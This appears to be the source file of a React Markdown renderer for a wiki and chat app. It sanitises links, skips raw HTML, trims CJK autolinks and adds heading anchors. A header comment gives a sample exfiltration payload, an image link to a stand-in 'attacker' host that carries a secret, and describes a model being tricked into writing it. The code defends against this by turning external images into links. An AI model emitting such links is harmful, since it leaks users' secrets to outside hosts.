"use client"

import { ImageIcon } from "lucide-react"
import * as React from "react"
import ReactMarkdown, { type Components, type Options } from "react-markdown"
import remarkGfm from "remark-gfm"

import { cn } from "@/lib/utils"
import { slugify } from "@/lib/wiki/pages"

// Text that a member or a model wrote, rendered as Markdown: bold, italics,
// links (bare URLs too), lists, quotes, code and GFM tables. It is safe for
// text nobody checked:
// - raw HTML is never rendered (skipHtml; no rehype-raw);
// - links keep only http, https, mailto and same-site paths;
// - images do not load by themselves, since a model can be tricked into
//   writing ![](https://attacker/?d=secret): each one is a link to click.
// Headings stay body size; the page around it owns the title.

const SAFE_URL = /^(https?:|mailto:|\/(?!\/)|#)/i

// GFM links a bare URL up to the next space, but Chinese puts no space
// after one: a link followed by a full-width comma would take the comma
// and the text after it into the link too. A bare link
// ends at the first full-width punctuation mark; the rest goes back to text.
const CJK_STOP = /[，。、；：！？）」』】〉》…]/

type MdNode = {
  type: string
  value?: string
  url?: string
  children?: MdNode[]
}

function trimCjkAutolinks() {
  const walk = (node: MdNode) => {
    const children = node.children
    if (!children) return
    for (let i = 0; i < children.length; i++) {
      const child = children[i]
      const text = child.children?.[0]
      const bare =
        child.type === "link" &&
        child.children?.length === 1 &&
        text?.type === "text" &&
        (text.value === child.url || `http://${text.value}` === child.url)
      const cut = bare ? (text!.value ?? "").search(CJK_STOP) : -1
      if (bare && cut > 0) {
        const kept = text!.value!.slice(0, cut)
        const rest = text!.value!.slice(cut)
        child.url = child.url!.slice(0, child.url!.length - rest.length)
        text!.value = kept
        children.splice(i + 1, 0, { type: "text", value: rest })
      } else walk(child)
    }
  }
  return (tree: MdNode) => walk(tree)
}

// Gives each heading the anchor the wiki's outline uses (lib/wiki/pages.ts
// slugify, with -1, -2 for repeats), so #section links land on it.
function headingIds() {
  return (tree: MdNode) => {
    const seen = new Map<string, number>()
    const text = (node: MdNode): string =>
      node.value ?? (node.children ?? []).map(text).join("")
    const walk = (node: MdNode) => {
      for (const child of node.children ?? []) {
        if (child.type === "heading") {
          let slug = slugify(text(child))
          const count = seen.get(slug) ?? 0
          seen.set(slug, count + 1)
          if (count) slug = `${slug}-${count}`
          const data = ((child as { data?: Record<string, unknown> }).data ??=
            {})
          data.hProperties = { id: slug, className: "scroll-mt-24" }
        } else walk(child)
      }
    }
    walk(tree)
  }
}

// A chat message is typed in a hurry, so a stray mark must not change it.
// It keeps only the Markdown nobody types by accident: `code`, fenced code,
// **bold**, ~~strike~~, lists ("- ", "1. "), > quotes, links and tables.
// These stay as typed:
// - a leading #, and a line of --- or === (no headings, no rules);
// - 4 leading spaces (no indented code);
// - <tags>, shown as text and never dropped;
// - one * or _ around a word, and __two underscores__ (2*3*4, __init__);
// - a single ~ (~5 min).
// Every line break shows where it was typed.
const OFF_IN_MESSAGES = [
  "codeIndented",
  "headingAtx",
  "setextUnderline",
  "thematicBreak",
  "htmlFlow",
  "htmlText",
]

type Positioned = MdNode & { position?: { start: { offset?: number } } }

function messageSyntax(this: unknown) {
  const data = (
    this as { data: () => { micromarkExtensions?: unknown[] } }
  ).data()
  ;(data.micromarkExtensions ??= []).push({
    disable: { null: OFF_IN_MESSAGES },
  })
  return (tree: MdNode, file: { value?: unknown }) => {
    const source = String(file.value ?? "")
    const walk = (node: MdNode) => {
      const children = node.children
      if (!children) return
      for (let i = 0; i < children.length; i++) {
        const child = children[i] as Positioned
        const at = child.position?.start.offset ?? -1
        const mark =
          child.type === "emphasis"
            ? source.charAt(at)
            : child.type === "strong" && source.startsWith("__", at)
              ? "__"
              : ""
        if (mark) {
          // Back to the marks as typed; what was inside is walked next.
          children.splice(
            i,
            1,
            { type: "text", value: mark },
            ...(child.children ?? []),
            { type: "text", value: mark }
          )
          i--
        } else if (child.type === "text" && child.value?.includes("\n")) {
          const lines = child.value.split("\n")
          children.splice(
            i,
            1,
            ...lines.flatMap((line, n) => [
              ...(n ? [{ type: "break" }] : []),
              ...(line ? [{ type: "text", value: line }] : []),
            ])
          )
        } else walk(child)
      }
    }
    walk(tree)
  }
}

/** Drops any link whose scheme is not on the safe list. */
function safeUrl(url: string) {
  const trimmed = url.trim()
  return SAFE_URL.test(trimmed) ? trimmed : ""
}

type Props = React.HTMLAttributes<HTMLElement> & { node?: unknown }

/** An element with our classes; react-markdown's `node` prop stays off the DOM. */
function styled(Tag: React.ElementType, classes: string) {
  function Element({ className, ...props }: Props) {
    const rest = { ...props }
    delete rest.node
    return <Tag className={cn(classes, className)} {...rest} />
  }
  return Element
}

function Link({
  className,
  href,
  ...props
}: React.AnchorHTMLAttributes<HTMLAnchorElement> & { node?: unknown }) {
  const rest = { ...props }
  delete rest.node
  if (!href) return <span {...rest} />
  const local = href.startsWith("/") || href.startsWith("#")
  // A wiki link to a page nobody wrote yet opens the form to write it.
  const missing = href.startsWith("/wiki/new?")
  return (
    <a
      href={href}
      target={local ? undefined : "_blank"}
      rel="noreferrer"
      className={cn(
        "break-words underline underline-offset-4 hover:decoration-2",
        missing ? "text-destructive decoration-dashed" : "text-primary",
        className
      )}
      {...rest}
    />
  )
}

function Image({
  src,
  alt,
}: React.ImgHTMLAttributes<HTMLImageElement> & { node?: unknown }) {
  const url = typeof src === "string" ? safeUrl(src) : ""
  const label = alt || "圖片"
  if (!url) return <span>{label}</span>
  // The wiki's own files are on this site and need the member's session,
  // so they cannot carry anything out: they load in place.
  if (url.startsWith("/wiki/files/"))
    return (
      // eslint-disable-next-line @next/next/no-img-element
      <img
        src={url}
        alt={label}
        loading="lazy"
        className="max-w-full rounded-control border border-border"
      />
    )
  return (
    <a
      href={url}
      target="_blank"
      rel="noreferrer"
      className="inline-flex items-center gap-1 text-primary underline underline-offset-4 hover:decoration-2 [&_svg]:size-4"
    >
      <ImageIcon aria-hidden />
      {label}
    </a>
  )
}

function Table({ className, ...props }: Props) {
  const rest = { ...props }
  delete rest.node
  return (
    <div className="overflow-x-auto">
      <table
        className={cn("w-full border-collapse text-left", className)}
        {...rest}
      />
    </div>
  )
}

const base: Components = {
  h1: styled("h3", "font-semibold"),
  h2: styled("h3", "font-semibold"),
  h3: styled("h4", "font-semibold"),
  h4: styled("h5", "font-medium"),
  h5: styled("h6", "font-medium"),
  h6: styled("h6", "font-medium"),
  a: Link,
  img: Image,
  ul: styled(
    "ul",
    "flex list-disc flex-col gap-1 pl-5 marker:text-muted-foreground"
  ),
  ol: styled(
    "ol",
    "flex list-decimal flex-col gap-1 pl-5 marker:text-muted-foreground"
  ),
  blockquote: styled(
    "blockquote",
    "border-l-2 border-border pl-4 text-muted-foreground"
  ),
  code: styled(
    "code",
    "bg-muted px-1 font-mono [pre_&]:bg-transparent [pre_&]:p-0"
  ),
  pre: styled(
    "pre",
    "overflow-x-auto rounded-control bg-muted p-4 font-mono leading-6"
  ),
  table: Table,
  th: styled(
    "th",
    "border-b border-border px-3 py-2 font-medium text-muted-foreground"
  ),
  td: styled("td", "border-b border-border px-3 py-2"),
  hr: styled("hr", "border-border"),
}

const InlineParagraph = styled("span", "")

// In a message the blocks sit closer and code takes less room, so a phone
// shows more of the text around it.
const messageParts: Components = {
  // The text is as wide as the pane; a picture is not.
  img: ({ src, alt }) => (
    <span className="inline-block max-w-prose">
      <Image src={src} alt={alt} />
    </span>
  ),
  pre: styled(
    "pre",
    "overflow-x-auto rounded-control bg-muted px-3 py-2 font-mono leading-6"
  ),
  th: styled(
    "th",
    "border-b border-border px-2 py-1 font-medium text-muted-foreground"
  ),
  td: styled("td", "border-b border-border px-2 py-1"),
}

function Markdown({
  children,
  className,
  components,
  remarkPlugins,
  inline = false,
  headingIds: withIds = false,
  message = false,
}: {
  /** The Markdown source. */
  children: string
  className?: string
  /** Overrides for single elements, merged over the defaults. */
  components?: Components
  /**
   * Extra remark plugins after GFM, for app tokens such as @mentions: a
   * plugin can turn text into a node with `data.hName` and `data.hProperties`.
   */
  remarkPlugins?: Options["remarkPlugins"]
  /** One line of text, such as a list item: paragraphs render as spans. */
  inline?: boolean
  /** Give headings anchors, for a long page with an outline. */
  headingIds?: boolean
  /**
   * A chat message: line breaks as typed, stray marks stay as typed (no
   * headings, rules, indented code, HTML or single-mark italics), and the
   * line height of the text around it.
   */
  message?: boolean
}) {
  const merged = React.useMemo<Components>(
    () => ({
      ...base,
      ...(message ? messageParts : {}),
      ...(inline ? { p: InlineParagraph } : {}),
      ...components,
    }),
    [components, inline, message]
  )
  const plugins = React.useMemo<NonNullable<Options["remarkPlugins"]>>(
    () => [
      message ? [remarkGfm, { singleTilde: false }] : remarkGfm,
      trimCjkAutolinks,
      ...(message ? [messageSyntax] : []),
      ...(withIds ? [headingIds] : []),
      ...(remarkPlugins ?? []),
    ],
    [remarkPlugins, withIds, message]
  )
  const Root = inline ? "span" : "div"
  return (
    <Root
      data-slot="markdown"
      className={cn(
        "min-w-0 break-words",
        message && "whitespace-normal",
        !inline &&
          (message ? "flex flex-col gap-2" : "flex flex-col gap-3 leading-7"),
        className
      )}
    >
      <ReactMarkdown
        remarkPlugins={plugins}
        components={merged}
        urlTransform={safeUrl}
        skipHtml
      >
        {children}
      </ReactMarkdown>
    </Root>
  )
}

export { Markdown }
